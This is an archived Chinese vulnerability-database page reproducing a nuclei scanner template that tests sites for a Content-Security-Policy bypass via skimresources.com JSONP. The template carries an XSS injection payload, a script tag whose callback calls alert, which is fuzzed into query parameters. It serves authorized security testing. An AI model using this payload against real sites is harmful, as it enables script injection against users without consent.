---
title: 'skimresources-r-csp-bypass: Content-Security-Policy Bypass - SkimResources R'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SkimResources R
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/skimresources-r-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/s7lr3M59lNwb3mKFpp_F31fo4Q9EN4UJq93msaUU-lLo-_bQhBcnfAlom10SUFYqtKe-Ryg8RFcwGAXuiMW5daQ4P0smpUQruX_KxRnaa6gBBfkbnEWlIbIK
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://arstechnica.com/civis/threads/what-is-skimresources-com-and-why-am-i-seeing-this-see-screenshot-only-at-ars.1424503/
---

# skimresources-r-csp-bypass: Content-Security-Policy Bypass - SkimResources R

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s7lr3M59lNwb3mKFpp_F31fo4Q9EN4UJq93msaUU-lLo-_bQhBcnfAlom10SUFYqtKe-Ryg8RFcwGAXuiMW5daQ4P0smpUQruX_KxRnaa6gBBfkbnEWlIbIK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SkimResources R
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: skimresources-r-csp-bypass

info:
  name: Content-Security-Policy Bypass - SkimResources R
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,skimresources-r,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "skimresources.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: skimresources_r_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://r.skimresources.com/api/?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "skimresources_r_csp_xss == true"
# digest: 4a0a00473045022100c41c138e2a713cd947f8a53199e43d30d760275d7f596c670d0d36eb5781b18c0220210df21641907c80e4e4fdc1f1dcfc581b6f3b2d0239e41a8f8e125fec34b9a6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_skimresources-r-csp-bypass-content-security-policy-bypass-skimresources-r.yaml`](../../pocs/2025/2025_skimresources-r-csp-bypass-content-security-policy-bypass-skimresources-r.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/skimresources-r-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://arstechnica.com/civis/threads/what-is-skimresources-com-and-why-am-i-seeing-this-see-screenshot-only-at-ars.1424503/
